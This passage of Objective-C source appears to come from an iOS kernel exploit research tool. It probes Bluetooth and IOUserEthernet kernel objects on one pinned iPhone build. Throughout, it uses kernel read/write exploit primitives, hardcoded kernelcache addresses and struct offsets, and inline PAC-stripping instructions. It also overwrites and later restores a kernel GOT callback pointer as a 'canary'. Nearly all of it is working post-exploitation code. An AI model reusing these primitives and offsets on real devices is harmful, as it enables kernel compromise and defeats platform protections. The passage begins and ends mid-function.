            targetConnectionServiceRelease == KERN_SUCCESS &&
            remoteConnectionClose == KERN_SUCCESS &&
            remoteServiceRelease == KERN_SUCCESS &&
            remoteScratchUnmap == 0 &&
            destroyResult == 0 && remoteSessionClosed &&
            getpid() == callerPID;
        BOOL success = effectProved && cleanupComplete;
        report[@"targetResidentBrokerEffectProved"] = @(effectProved);
        report[@"cleanupComplete"] = @(cleanupComplete);
        report[@"bluetoothIOUserEthernetTargetResidentBrokerProved"] = @(
            success);
        if (success) {
            report[@"evidenceClass"] = @"physical-proved";
            report[@"result"] =
                @"physical-bluetooth-iouserethernet-target-resident-broker-proved";
            report[@"failureStage"] = @"";
        } else {
            report[@"evidenceClass"] = @"physical-negative";
            if (bootstrapLivenessFailure) {
                report[@"result"] = cleanupComplete
                    ? @"failed-remotecall-bootstrap-liveness"
                    : @"failed-remotecall-bootstrap-liveness-cleanup";
            } else {
                report[@"result"] = cleanupComplete
                    ? @"failed-bluetooth-iouserethernet-target-resident-broker"
                    : @"failed-bluetooth-iouserethernet-target-resident-broker-cleanup";
            }
            report[@"failureStage"] = failureStage ?: @"unknown";
        }
    }

    CNDPhysicalBluetoothBrokerPersist(report);
    return [report copy];
}

BOOL CNDPhysicalBluetoothIOUserEthernetBrokerProbeIsSupported(
    NSString * _Nullable * _Nullable reasonOut)
{
    NSString *product = CNDPhysicalBluetoothBrokerSysctlString("hw.machine");
    NSString *build = CNDPhysicalBluetoothBrokerSysctlString("kern.osversion");
    BOOL physical = !cnd_lab_vphone_guest();
    BOOL supported = physical &&
        [product isEqualToString:@CND_BT_BROKER_PRODUCT] &&
        [build isEqualToString:@CND_BT_BROKER_BUILD];
    if (reasonOut) {
        if (!physical) {
            *reasonOut = @"Physical bluetoothd broker probe; vPhone is refused.";
        } else if (supported) {
            *reasonOut = @"Exact physical iPhone17,2 / 23A341 target matched.";
        } else {
            *reasonOut = [NSString stringWithFormat:
                @"Requires physical iPhone17,2 on 23A341; this device is %@ on %@.",
                product.length ? product : @"unknown hardware",
                build.length ? build : @"unknown build"];
        }
    }
    return supported;
}

BOOL CNDPhysicalBluetoothIOUserEthernetBrokerProbeIsRunning(void)
{
    return __sync_fetch_and_add(
        &gCNDPhysicalBluetoothBrokerProbeRunning, 0) != 0;
}

void CNDPhysicalBluetoothIOUserEthernetBrokerProbeRun(
    CNDPhysicalBluetoothIOUserEthernetBrokerProbeCompletion completion)
{
    if (!__sync_bool_compare_and_swap(
            &gCNDPhysicalBluetoothBrokerProbeRunning, 0, 1)) {
        NSDictionary *report = @{
            @"schema": @"com.zeroxjf.cyanide.physical-bluetooth-iouserethernet-broker-probe",
            @"schemaVersion": @5,
            @"evidenceClass": @"not-run",
            @"result": @"refused-already-running",
        };
        if (completion) completion(report);
        return;
    }

    dispatch_async(dispatch_get_global_queue(
        QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            NSDictionary<NSString *, id> *report =
                CNDPhysicalBluetoothIOUserEthernetBrokerProbeRunOnce();
            __sync_lock_release(&gCNDPhysicalBluetoothBrokerProbeRunning);
            if (completion) {
                dispatch_async(dispatch_get_main_queue(), ^{
                    completion(report);
                });
            }
        }
    });
}

#pragma mark - Target-resident selector-0 lifecycle probe

#define CND_BT_SELECTOR_SCHEMA \
    "com.zeroxjf.cyanide.physical-bluetooth-iouserethernet-selector-probe"
#define CND_BT_SELECTOR_PREFIX "c26"
#define CND_BT_SELECTOR_PAYLOAD_OFFSET 0x400U
#define CND_BT_SELECTOR_CREATE_POLLS 40U
#define CND_BT_SELECTOR_CLEANUP_POLLS 60U
#define CND_BT_SELECTOR_POLL_US 50000U
#define CND_BT_SELECTOR_IFNET_LIST_LIMIT 256U
#define CND_BT_SELECTOR_INDEX_CONTROL_REQUEST_OFFSET 0x200U
#define CND_BT_SELECTOR_INDEX_MULTICAST_REQUEST_OFFSET 0x300U

enum {
    CNDPhysicalBluetoothSelectorIOMachPortObjectOffset = 0x20,
    CNDPhysicalBluetoothSelectorIOServiceStateOffset = 0x48,
    CNDPhysicalBluetoothSelectorUserClientProviderOffset = 0xd8,
    CNDPhysicalBluetoothSelectorUserClientControllerOffset = 0xe0,
    CNDPhysicalBluetoothSelectorUserClientNotificationPortOffset = 0xe8,
    CNDPhysicalBluetoothSelectorInterfaceIfnetOffset = 0x90,
    CNDPhysicalBluetoothSelectorInterfaceNetworkStateOffset = 0xd8,
    CNDPhysicalBluetoothSelectorControllerInterfaceOffset = 0x120,
    CNDPhysicalBluetoothSelectorControllerDataClientOffset = 0x160,
    CNDPhysicalBluetoothSelectorIfnetNameOffset = 0x18,
    CNDPhysicalBluetoothSelectorIfnetXNameOffset = 0x20,
    CNDPhysicalBluetoothSelectorIfnetLinkNextOffset = 0x38,
    CNDPhysicalBluetoothSelectorIfnetLinkPreviousOffset = 0x40,
    CNDPhysicalBluetoothSelectorIfnetReferenceFlagsOffset = 0x78,
    CNDPhysicalBluetoothSelectorIfnetIndexOffset = 0xb8,
    CNDPhysicalBluetoothSelectorIfnetUnitOffset = 0xba,
    CNDPhysicalBluetoothSelectorIfnetFlagsOffset = 0xbe,
    CNDPhysicalBluetoothSelectorLegacyIfOutputOffset = 0x238,
    CNDPhysicalBluetoothSelectorIfnetCheckMultiOffset = 0x2a8,
    CNDPhysicalBluetoothSelectorIfnetProtoHashCountOffset = 0x2b0,
    CNDPhysicalBluetoothSelectorIfnetProtoHashOffset = 0x2b8,
};

enum {
    CNDPhysicalBluetoothSelectorIOServiceInactive = 0x1,
    CNDPhysicalBluetoothSelectorIfnetEmbryonic = 0x1,
    CNDPhysicalBluetoothSelectorIfnetAttached = 0x2,
    CNDPhysicalBluetoothSelectorIfnetDetaching = 0x4,
    CNDPhysicalBluetoothSelectorIfnetReady = 0x8,
};

#define CND_BT_SELECTOR_OBJECT_MIN UINT64_C(0xffffffdc00000000)
#define CND_BT_SELECTOR_OBJECT_MAX UINT64_C(0xfffffffbffffffff)
#define CND_BT_SELECTOR_VIRTUAL_MIN UINT64_C(0xfffffe0000000000)
#define CND_BT_SELECTOR_VIRTUAL_MAX UINT64_C(0xfffffffffffffff8)

/* Exact iPhone17,2 / 23A341 statics derived from the pinned kernelcache.
 * initIfnetParams loads the first address from the source GOT, signs it with
 * IA/0xe4fe, and stores it in the ifnet-init params.  The chosen canary is an
 * existing BTI-compatible `return ENOEXEC` entry; no executable memory is
 * created and no callback field is written. */
static const uint64_t CNDPhysicalBluetoothSelectorStaticEtherCheckMulti =
    UINT64_C(0xfffffff00849044c);
static const uint64_t CNDPhysicalBluetoothSelectorStaticCheckMultiGOT =
    UINT64_C(0xfffffff0080b4020);
static const uint64_t CNDPhysicalBluetoothSelectorStaticInitIfnetParams =
    UINT64_C(0xfffffff00a6da548);
static const uint64_t CNDPhysicalBluetoothSelectorStaticCheckMultiProducer =
    UINT64_C(0xfffffff00a6da6f4);
static const uint64_t CNDPhysicalBluetoothSelectorStaticENOEXECReturn =
    UINT64_C(0xfffffff008a4b5d8);
static const uint32_t CNDPhysicalBluetoothSelectorExpectedBTIC =
    UINT32_C(0xd503245f);
static const uint32_t CNDPhysicalBluetoothSelectorExpectedCheckMultiProducer[5] = {
    UINT32_C(0xd0feced0), /* adrp x16, source GOT page */
    UINT32_C(0xf9401210), /* ldr x16, [x16, #0x20] */
    UINT32_C(0xd29c9fd1), /* mov x17, #0xe4fe */
    UINT32_C(0xdac10230), /* pacia x16, x17 */
    UINT32_C(0xf9002670), /* str x16, [x19, #0x48] */
};
static const uint32_t CNDPhysicalBluetoothSelectorExpectedENOEXEC[3] = {
    UINT32_C(0xd503245f), /* bti c */
    UINT32_C(0x52800100), /* mov w0, #ENOEXEC */
    UINT32_C(0xd65f03c0), /* ret */
};

typedef struct {
    uint64_t sourceAddress;
    uint64_t originalRaw;
    uint64_t originalTarget;
    uint64_t chosenTarget;
    uint8_t originalRegion[EARLY_KRW_LENGTH];
    uint8_t armedRegion[EARLY_KRW_LENGTH];
    BOOL snapshotCaptured;
    BOOL writeAttempted;
    BOOL armed;
    BOOL immediateRestored;
    BOOL finalRestored;
    NSUInteger restoreAttempts;
} CNDPhysicalBluetoothSelectorChosenCallbackCanary;

/* Exact iPhone17,2 / 23A341 vtable address points. IOMachPort+0x20 is the
 * kernel-authenticated OSObject owned by an IOKit port. The IOService state
 * offset is independently witnessed by getState() at 0xfffffff00892239c
 * (`ldr w0, [x0, #0x48]`). _ifnet_detach at 0xfffffff008484b68 reads and
 * updates if_refflags at +0x78 (notably 0xfffffff008484c70..0x84cd0). */
static const uint64_t CNDPhysicalBluetoothSelectorStaticIOMachPortVtable =
    UINT64_C(0xfffffff007c79000);
static const uint64_t CNDPhysicalBluetoothSelectorStaticUserClientVtable =
    UINT64_C(0xfffffff00815b158);
static const uint64_t CNDPhysicalBluetoothSelectorStaticControllerVtable =
    UINT64_C(0xfffffff00815be60);
static const uint64_t CNDPhysicalBluetoothSelectorStaticInterfaceVtable =
    UINT64_C(0xfffffff00815c6f0);

/* Exact iPhone17,2 / 23A341 ifnet lookup anchors. The matching XNU struct
 * layout puts if_name, if_xname, if_link, if_index, and if_unit at the
 * offsets above. The pinned _ifnet_detach bytes at
 * 0xfffffff008484dc0..0xfffffff008484e1c remove if_link through +0x38/+0x40
 * and address ifnet_head at 0xfffffff00b288800. This probe only reads them. */
static const uint64_t CNDPhysicalBluetoothSelectorStaticIfnetHead =
    UINT64_C(0xfffffff00b288800);

static void CNDPhysicalBluetoothSelectorPersist(
    NSMutableDictionary<NSString *, id> *report)
{
    report[@"completedAt"] = @([[NSDate date] timeIntervalSince1970]);
    NSArray<NSString *> *documents = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *directory = documents.firstObject ?: NSTemporaryDirectory();
    NSString *path = [directory stringByAppendingPathComponent:
        @"CNDPhysicalBluetoothIOUserEthernetSelectorProbe.json"];
    report[@"reportPath"] = path;
    NSData *data = [NSJSONSerialization dataWithJSONObject:report
        options:NSJSONWritingPrettyPrinted | NSJSONWritingSortedKeys
        error:nil];
    report[@"reportSaved"] = @(data && [data writeToFile:path
        options:NSDataWritingAtomic error:nil]);
}

static NSString *CNDPhysicalBluetoothSelectorDataHex(NSData *data)
{
    if (![data isKindOfClass:NSData.class] || data.length == 0) return @"";
    const uint8_t *bytes = data.bytes;
    NSMutableString *value = [NSMutableString stringWithCapacity:
        data.length * 2];
    for (NSUInteger i = 0; i < data.length; i++) {
        [value appendFormat:@"%02x", bytes[i]];
    }
    return value;
}

static NSArray<NSDictionary<NSString *, id> *> *
CNDPhysicalBluetoothSelectorInterfaces(void)
{
    NSMutableArray<NSDictionary<NSString *, id> *> *result =
        [NSMutableArray array];
    CFMutableDictionaryRef matching =
        IOServiceMatching("IOUserEthernetInterface");
    io_iterator_t iterator = IO_OBJECT_NULL;
    kern_return_t matchingResult = matching
        ? IOServiceGetMatchingServices(MACH_PORT_NULL, matching, &iterator)
        : KERN_RESOURCE_SHORTAGE;
    if (matchingResult != KERN_SUCCESS || !MACH_PORT_VALID(iterator)) {
        return result;
    }

    for (;;) {
        io_service_t service = IOIteratorNext(iterator);
        if (!MACH_PORT_VALID(service)) break;
        uint64_t registryID = 0;
        kern_return_t registryResult =
            IORegistryEntryGetRegistryEntryID(service, &registryID);
        CFTypeRef bsdName = IORegistryEntryCreateCFProperty(
            service, CFSTR("BSD Name"), kCFAllocatorDefault, 0);
        CFTypeRef macAddress = IORegistryEntryCreateCFProperty(
            service, CFSTR("IOMACAddress"), kCFAllocatorDefault, 0);
        io_string_t path = {0};
        kern_return_t pathResult = IORegistryEntryGetPath(
            service, kIOServicePlane, path);
        NSMutableDictionary<NSString *, id> *entry =
            [NSMutableDictionary dictionaryWithDictionary:@{
                @"registryID": registryResult == KERN_SUCCESS
                    ? CNDPhysicalBluetoothBrokerHex(registryID) : @"",
                @"registryIDResult": @(registryResult),
                @"path": pathResult == KERN_SUCCESS
                    ? ([NSString stringWithUTF8String:path] ?: @"") : @"",
            }];
        if (bsdName && CFGetTypeID(bsdName) == CFStringGetTypeID()) {
            entry[@"bsdName"] = (__bridge NSString *)bsdName;
        }
        if (macAddress && CFGetTypeID(macAddress) == CFDataGetTypeID()) {
            entry[@"macAddress"] = CNDPhysicalBluetoothSelectorDataHex(
                (__bridge NSData *)macAddress);
        }
        if (bsdName) CFRelease(bsdName);
        if (macAddress) CFRelease(macAddress);
        [result addObject:entry];
        (void)IOObjectRelease(service);
    }
    (void)IOObjectRelease(iterator);
    return result;
}

static NSSet<NSString *> *CNDPhysicalBluetoothSelectorRegistryIDs(
    NSArray<NSDictionary<NSString *, id> *> *interfaces)
{
    NSMutableSet<NSString *> *result = [NSMutableSet set];
    for (NSDictionary<NSString *, id> *entry in interfaces) {
        NSString *registryID = [entry[@"registryID"]
            isKindOfClass:NSString.class] ? entry[@"registryID"] : nil;
        if (registryID.length > 0) [result addObject:registryID];
    }
    return result;
}

static NSArray<NSDictionary<NSString *, id> *> *
CNDPhysicalBluetoothSelectorNewPrefixedInterfaces(
    NSSet<NSString *> *beforeIDs,
    NSArray<NSDictionary<NSString *, id> *> *interfaces,
    NSString *expectedMAC)
{
    NSMutableArray<NSDictionary<NSString *, id> *> *result =
        [NSMutableArray array];
    for (NSDictionary<NSString *, id> *entry in interfaces) {
        NSString *registryID = [entry[@"registryID"]
            isKindOfClass:NSString.class] ? entry[@"registryID"] : nil;
        NSString *bsdName = [entry[@"bsdName"]
            isKindOfClass:NSString.class] ? entry[@"bsdName"] : nil;
        NSString *macAddress = [entry[@"macAddress"]
            isKindOfClass:NSString.class] ? entry[@"macAddress"] : nil;
        if (registryID.length > 0 && ![beforeIDs containsObject:registryID] &&
            [bsdName hasPrefix:@CND_BT_SELECTOR_PREFIX] &&
            (expectedMAC.length == 0 ||
                [macAddress isEqualToString:expectedMAC])) {
            [result addObject:entry];
        }
    }
    return result;
}

static BOOL CNDPhysicalBluetoothSelectorKernelObject(uint64_t value)
{
    return value >= CND_BT_SELECTOR_OBJECT_MIN &&
        value <= CND_BT_SELECTOR_OBJECT_MAX &&
        (value & UINT64_C(0x7)) == 0;
}

static BOOL CNDPhysicalBluetoothSelectorVirtualAddress(uint64_t value)
{
    return value >= CND_BT_SELECTOR_VIRTUAL_MIN &&
        value < CND_BT_SELECTOR_VIRTUAL_MAX &&
        (value & UINT64_C(0x3)) == 0;
}

__attribute__((naked))
static uint64_t CNDPhysicalBluetoothSelectorStripDataPointer(uint64_t value)
{
    __asm__ volatile(".long 0xdac147e0"); /* xpacd x0 */
    __asm__ volatile("ret");
}

__attribute__((naked))
static uint64_t CNDPhysicalBluetoothSelectorStripInstructionPointer(
    uint64_t value)
{
    __asm__ volatile(".long 0xdac143e0"); /* xpaci x0 */
    __asm__ volatile("ret");
}

static BOOL CNDPhysicalBluetoothSelectorReadChecked(
    uint64_t address, void *buffer, size_t size,
    NSUInteger *attemptCount, NSUInteger *successCount)
{
    if (attemptCount) (*attemptCount)++;
    BOOL success = kexploit_krw_read_checked(address, buffer, size);
    if (success && successCount) (*successCount)++;
    return success;
}

static BOOL CNDPhysicalBluetoothSelectorReadU64Checked(
    uint64_t address, uint64_t *valueOut,
    NSUInteger *attemptCount, NSUInteger *successCount)
{
    if (!valueOut) return NO;
    *valueOut = 0;
    return CNDPhysicalBluetoothSelectorReadChecked(
        address, valueOut, sizeof(*valueOut),
        attemptCount, successCount);
}

static BOOL CNDPhysicalBluetoothSelectorPrepareChosenCallbackCanary(
    CNDPhysicalBluetoothSelectorChosenCallbackCanary *canary,
    NSMutableDictionary<NSString *, id> *report)
{
    if (canary == NULL || report == nil) return NO;
    memset(canary, 0, sizeof(*canary));
    canary->sourceAddress =
        CNDPhysicalBluetoothSelectorStaticCheckMultiGOT + g_kernel_slide;
    canary->chosenTarget =
        CNDPhysicalBluetoothSelectorStaticENOEXECReturn + g_kernel_slide;

    NSUInteger attempts = 0;
    NSUInteger successes = 0;
    uint32_t producer[
        sizeof(CNDPhysicalBluetoothSelectorExpectedCheckMultiProducer) /
            sizeof(uint32_t)] = {0};
    uint32_t chosen[
        sizeof(CNDPhysicalBluetoothSelectorExpectedENOEXEC) /
            sizeof(uint32_t)] = {0};
    BOOL sourceRead =
        (canary->sourceAddress % EARLY_KRW_LENGTH) == 0 &&
        CNDPhysicalBluetoothSelectorReadChecked(
            canary->sourceAddress, canary->originalRegion,
            sizeof(canary->originalRegion), &attempts, &successes);
    BOOL producerRead = CNDPhysicalBluetoothSelectorReadChecked(
        CNDPhysicalBluetoothSelectorStaticCheckMultiProducer + g_kernel_slide,
        producer, sizeof(producer), &attempts, &successes);
    BOOL chosenRead = CNDPhysicalBluetoothSelectorReadChecked(
        canary->chosenTarget, chosen, sizeof(chosen), &attempts, &successes);
    if (sourceRead) {
        memcpy(&canary->originalRaw, canary->originalRegion,
            sizeof(canary->originalRaw));
        canary->originalTarget =
            CNDPhysicalBluetoothSelectorStripInstructionPointer(
                canary->originalRaw);
        memcpy(canary->armedRegion, canary->originalRegion,
            sizeof(canary->armedRegion));
        memcpy(canary->armedRegion, &canary->chosenTarget,
            sizeof(canary->chosenTarget));
    }

    uint64_t expectedOriginal =
        CNDPhysicalBluetoothSelectorStaticEtherCheckMulti + g_kernel_slide;
    BOOL sourceExact = sourceRead &&
        (canary->originalRaw == expectedOriginal ||
            canary->originalTarget == expectedOriginal);
    BOOL producerExact = producerRead && memcmp(
        producer, CNDPhysicalBluetoothSelectorExpectedCheckMultiProducer,
        sizeof(producer)) == 0;
    BOOL chosenExact = chosenRead && memcmp(
        chosen, CNDPhysicalBluetoothSelectorExpectedENOEXEC,
        sizeof(chosen)) == 0;
    canary->snapshotCaptured = sourceExact && producerExact && chosenExact;

    report[@"callbackSourceAddress"] =
        CNDPhysicalBluetoothBrokerHex(canary->sourceAddress);
    report[@"callbackSourceRegionLength"] = @(sizeof(canary->originalRegion));
    report[@"callbackSourceOriginalRegion"] = sourceRead
        ? CNDPhysicalBluetoothSelectorDataHex([NSData dataWithBytes:
            canary->originalRegion length:sizeof(canary->originalRegion)])
        : @"";
    report[@"callbackSourceArmedRegion"] = sourceRead
        ? CNDPhysicalBluetoothSelectorDataHex([NSData dataWithBytes:
            canary->armedRegion length:sizeof(canary->armedRegion)])
        : @"";
    report[@"callbackSourceOriginalRaw"] =
        CNDPhysicalBluetoothBrokerHex(canary->originalRaw);
    report[@"callbackSourceOriginalTarget"] =
        CNDPhysicalBluetoothBrokerHex(canary->originalTarget);
    report[@"callbackSourceExpectedStockTarget"] =
        CNDPhysicalBluetoothBrokerHex(expectedOriginal);
    report[@"callbackSourceChosenTarget"] =
        CNDPhysicalBluetoothBrokerHex(canary->chosenTarget);
    report[@"callbackSourceChosenKind"] = @"existing-bti-return-enoexec";
    report[@"callbackSourceInitIfnetParams"] =
        CNDPhysicalBluetoothBrokerHex(
            CNDPhysicalBluetoothSelectorStaticInitIfnetParams +
                g_kernel_slide);
    report[@"callbackSourceProducerAddress"] =
        CNDPhysicalBluetoothBrokerHex(
            CNDPhysicalBluetoothSelectorStaticCheckMultiProducer +
                g_kernel_slide);
    report[@"callbackSourceProducerDiscriminator"] = @"0xe4fe";
    report[@"callbackSourceProducerRead"] = @(producerRead);
    report[@"callbackSourceProducerExact"] = @(producerExact);
    report[@"callbackSourceChosenInstructionsRead"] = @(chosenRead);
    report[@"callbackSourceChosenInstructionsExact"] = @(chosenExact);
    report[@"callbackSourceOriginalExact"] = @(sourceExact);
    report[@"callbackSourceSnapshotCaptured"] = @(
        canary->snapshotCaptured);
    report[@"callbackSourcePreflightReadAttempts"] = @(attempts);
    report[@"callbackSourcePreflightReadSuccesses"] = @(successes);
    return canary->snapshotCaptured;
}

static BOOL CNDPhysicalBluetoothSelectorArmChosenCallbackCanary(
    CNDPhysicalBluetoothSelectorChosenCallbackCanary *canary,
    NSMutableDictionary<NSString *, id> *report)
{
    if (canary == NULL || report == nil || !canary->snapshotCaptured ||
        canary->writeAttempted) return NO;
    canary->writeAttempted = YES;
    report[@"gotMutationAttempted"] = @YES;
    report[@"callbackSourceMutationAttempted"] = @YES;
    report[@"callbackSourceMutationAPI"] =
        @"kexploit_early_kwrite32bytes_checked";
    BOOL writeAccepted = kexploit_early_kwrite32bytes_checked(
        canary->sourceAddress, canary->armedRegion);
    uint8_t observed[EARLY_KRW_LENGTH] = {0};
    NSUInteger attempts = 0;
    NSUInteger successes = 0;
    BOOL readback = CNDPhysicalBluetoothSelectorReadChecked(
        canary->sourceAddress, observed, sizeof(observed),
        &attempts, &successes);
    BOOL exact = readback && memcmp(
        observed, canary->armedRegion, sizeof(observed)) == 0;
    canary->armed = writeAccepted && exact;
    report[@"callbackSourceMutationWriteAccepted"] = @(writeAccepted);
    report[@"callbackSourceMutationReadback"] = @(readback);
    report[@"callbackSourceMutationReadbackExact"] = @(exact);
    report[@"callbackSourceMutationReadbackRegion"] = readback
        ? CNDPhysicalBluetoothSelectorDataHex([NSData dataWithBytes:observed
            length:sizeof(observed)]) : @"";
    report[@"callbackSourceMutationArmed"] = @(canary->armed);
    return canary->armed;
}

static BOOL CNDPhysicalBluetoothSelectorRestoreChosenCallbackCanary(
    CNDPhysicalBluetoothSelectorChosenCallbackCanary *canary,
    NSString *phase, NSMutableDictionary<NSString *, id> *report)
{
    if (canary == NULL || report == nil || !canary->snapshotCaptured ||
        phase.length == 0) return NO;
    NSString *prefix = [@"callbackSource" stringByAppendingString:phase];
    uint8_t observed[EARLY_KRW_LENGTH] = {0};
    NSUInteger readAttempts = 0;
    NSUInteger readSuccesses = 0;
    BOOL read = CNDPhysicalBluetoothSelectorReadChecked(
        canary->sourceAddress, observed, sizeof(observed),
        &readAttempts, &readSuccesses);
    BOOL exact = read && memcmp(
        observed, canary->originalRegion, sizeof(observed)) == 0;
    BOOL writeAcceptedEveryAttempt = YES;
    NSUInteger phaseRestoreAttempts = 0;
    for (NSUInteger attempt = 0; !exact && attempt < 3; attempt++) {
        phaseRestoreAttempts++;
        canary->restoreAttempts++;
        BOOL writeAccepted = kexploit_early_kwrite32bytes_checked(
            canary->sourceAddress, canary->originalRegion);
        writeAcceptedEveryAttempt &= writeAccepted;
        memset(observed, 0, sizeof(observed));
        read = CNDPhysicalBluetoothSelectorReadChecked(
            canary->sourceAddress, observed, sizeof(observed),
            &readAttempts, &readSuccesses);
        exact = read && memcmp(
            observed, canary->originalRegion, sizeof(observed)) == 0;
    }
    report[[prefix stringByAppendingString:@"RestoreAttempts"]] = @(
        phaseRestoreAttempts);
    report[[prefix stringByAppendingString:@"RestoreWritesAccepted"]] = @(
        writeAcceptedEveryAttempt);
    report[[prefix stringByAppendingString:@"Readback"]] = @(read);
    report[[prefix stringByAppendingString:@"ReadbackExact"]] = @(exact);
    report[[prefix stringByAppendingString:@"ReadbackRegion"]] = read
        ? CNDPhysicalBluetoothSelectorDataHex([NSData dataWithBytes:observed
            length:sizeof(observed)]) : @"";
    report[[prefix stringByAppendingString:@"ReadAttempts"]] = @(
        readAttempts);
    report[[prefix stringByAppendingString:@"ReadSuccesses"]] = @(
        readSuccesses);
    if ([phase isEqualToString:@"Immediate"]) {
        canary->immediateRestored = exact;
    } else if ([phase isEqualToString:@"Final"]) {
        canary->finalRestored = exact;
    }
    report[@"callbackSourceTotalRestoreAttempts"] = @(
        canary->restoreAttempts);
    return exact;
}

static uint64_t CNDPhysicalBluetoothSelectorDecodeSMRPointer(uint64_t raw)
{
    uint64_t value = CNDPhysicalBluetoothSelectorStripDataPointer(raw);
    if (t1sz_boot == 0 || t1sz_boot >= 62) return 0;
    uint64_t bits = smr_base << (62 - t1sz_boot);
    if ((value & bits) == 0) {
        return (value & (UINT64_C(0xffffffffffffc000) & ~bits)) | bits;
    }
    return value & UINT64_C(0xffffffffffffffe0);
}

static BOOL CNDPhysicalBluetoothSelectorReadExactVtable(
    uint64_t object, uint64_t staticVtable,
    NSUInteger *attemptCount, NSUInteger *successCount,
    uint64_t *rawOut, uint64_t *strippedOut)
{
    if (rawOut) *rawOut = 0;
    if (strippedOut) *strippedOut = 0;
    if (!CNDPhysicalBluetoothSelectorKernelObject(object)) return NO;
    uint64_t raw = 0;
    if (!CNDPhysicalBluetoothSelectorReadU64Checked(
            object, &raw, attemptCount, successCount)) return NO;
    uint64_t stripped =
        CNDPhysicalBluetoothSelectorStripDataPointer(raw);
    if (rawOut) *rawOut = raw;
    if (strippedOut) *strippedOut = stripped;
    return stripped == staticVtable + g_kernel_slide;
}

static BOOL CNDPhysicalBluetoothSelectorReadIfnetName(
    uint64_t rawPointer, char bytes[IFNAMSIZ], NSString **nameOut,
    uint64_t *pointerOut, NSUInteger *attemptCount,
    NSUInteger *successCount)
{
    if (bytes == NULL) return NO;
    memset(bytes, 0, IFNAMSIZ);
    if (nameOut) *nameOut = @"";
    uint64_t pointer = CNDPhysicalBluetoothSelectorStripDataPointer(
        rawPointer);
    if (pointerOut) *pointerOut = pointer;
    if (pointer < CND_BT_SELECTOR_VIRTUAL_MIN ||
        pointer >= CND_BT_SELECTOR_VIRTUAL_MAX) {
        return NO;
    }
    if (!CNDPhysicalBluetoothSelectorReadChecked(
            pointer, bytes, IFNAMSIZ, attemptCount, successCount)) {
        return NO;
    }
    size_t length = strnlen(bytes, IFNAMSIZ);
    if (length >= IFNAMSIZ) return NO;
    NSString *name = [[NSString alloc] initWithBytes:bytes
        length:length encoding:NSUTF8StringEncoding];
    if (nameOut) *nameOut = name ?: @"";
    return name != nil;
}

/* Mirror XNU ifunit_extract(): every trailing decimal digit belongs to the
 * unit.  A driver stem that itself ends in digits therefore cannot be
 * addressed through name-based ifreq ioctls when the concatenated xname is
 * ambiguous (for example c26 + 8 -> c268, parsed back as c + 268). */
static BOOL CNDPhysicalBluetoothSelectorParseIfunitName(
    NSString *xname, NSString **stemOut, int *unitOut)
{
    if (stemOut) *stemOut = @"";
    if (unitOut) *unitOut = -1;
    const char *source = xname.UTF8String;
    if (source == NULL) return NO;
    size_t length = strlen(source);
    if (length < 2 || length > IFNAMSIZ ||
        (source[0] >= '0' && source[0] <= '9')) {
        return NO;
    }
    size_t cursor = length;
    int unit = 0;
    int multiplier = 1;
    while (cursor > 0) {
        char value = source[cursor - 1];
        if (value < '0' || value > '9') break;
        unit += (value - '0') * multiplier;
        if (unit > 1000000) return NO;
        multiplier *= 10;
        cursor--;
    }
    if (cursor == 0 || cursor == length) return NO;
    NSString *stem = [[NSString alloc] initWithBytes:source
        length:cursor encoding:NSUTF8StringEncoding];
    if (stem.length == 0) return NO;
    if (stemOut) *stemOut = stem;
    if (unitOut) *unitOut = unit;
    return YES;
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
    NSString *stage, uint64_t ifnet, NSString *expectedBSDName)
{
    _Static_assert(IFNAMSIZ == 16,
        "selector ifnet names require the pinned 16-byte ABI");
    NSMutableDictionary<NSString *, id> *result =
        [NSMutableDictionary dictionary];
    result[@"stage"] = stage ?: @"unknown";
    result[@"readOnly"] = @YES;
    result[@"targetIfnet"] = CNDPhysicalBluetoothBrokerHex(ifnet);
    result[@"expectedBSDName"] = expectedBSDName ?: @"";
    result[@"listTraversalLimit"] = @(CND_BT_SELECTOR_IFNET_LIST_LIMIT);
    result[@"ifnetListLockHeld"] = @NO;
    result[@"ifnetListAtomicSnapshot"] = @NO;
    result[@"claimBoundary"] =
        @"A complete bounded traversal proves the checked read sequence, not an atomic list snapshot; pre/post joins and the independent lifecycle timeline bound concurrent-change ambiguity.";

    NSUInteger readAttempts = 0;
    NSUInteger readSuccesses = 0;
    uint64_t nameRaw = 0;
    uint64_t xnameRaw = 0;
    uint64_t namePointer = 0;
    uint64_t xnamePointer = 0;
    uint64_t linkNextRaw = 0;
    uint64_t linkPreviousRaw = 0;
    uint64_t protoHashCount = 0;
    uint64_t protoHashRaw = 0;
    uint64_t protoHash = 0;
    uint64_t pfInetBucketRaw = 0;
    uint16_t ifnetIndex = 0;
    int16_t ifnetUnit = -1;
    uint16_t ifnetFlags = 0;
    BOOL targetValid = CNDPhysicalBluetoothSelectorKernelObject(ifnet);
    BOOL fieldsRead = targetValid &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetNameOffset,
            &nameRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetXNameOffset,
            &xnameRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetLinkNextOffset,
            &linkNextRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetLinkPreviousOffset,
            &linkPreviousRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetIndexOffset,
            &ifnetIndex, sizeof(ifnetIndex),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetUnitOffset,
            &ifnetUnit, sizeof(ifnetUnit),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetFlagsOffset,
            &ifnetFlags, sizeof(ifnetFlags),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet +
                CNDPhysicalBluetoothSelectorIfnetProtoHashCountOffset,
            &protoHashCount, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
